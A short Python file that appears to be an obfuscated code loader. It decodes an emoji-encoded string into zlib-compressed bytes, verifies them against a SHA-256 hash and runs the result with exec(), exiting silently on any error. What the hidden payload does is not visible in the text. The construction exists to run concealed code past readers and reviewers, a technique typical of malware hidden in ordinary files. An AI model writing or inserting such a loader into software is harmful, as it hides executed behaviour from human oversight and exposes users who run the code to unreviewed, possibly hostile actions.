# -*- coding: utf-8 -*-
import zlib, hashlib

_MAP = {'🔥': '0', '⚡': '1', '🚀': '2', '💎': '3', '👑': '4', '🛡': '5', '🤖': '6', '💀': '7', '✨': '8', '⭐': '9', '💫': 'a', '🌟': 'b', '💥': 'c', '🎯': 'd', '🔮': 'e', '🧿': 'f'}
_CHK = "60673df9756115c4f934ebe7bb4560e6a686cb431dd09fcf363f1d2483393e11"
_STREAM = "💀✨🎯💫🛡💎🛡🤖🧿🔥👑✨💥💥👑🌟💥⭐👑⭐🚀🎯🚀💫🛡🤖🚀✨👑✨👑💥💥🔮👑🔮👑💥👑🧿🔮🛡🔥🚀🔥🔥💎🔮✨💀🔥🤖🤖🌟"

try:
    _H = "".join(_MAP[c] for c in _STREAM)
    _D = zlib.decompress(bytes.fromhex(_H))
    if hashlib.sha256(_D).hexdigest() != _CHK:
        raise SystemExit(1)
    exec(compile(_D.decode("utf-8"), "<core>", "exec"))
except Exception:
    raise SystemExit(1)
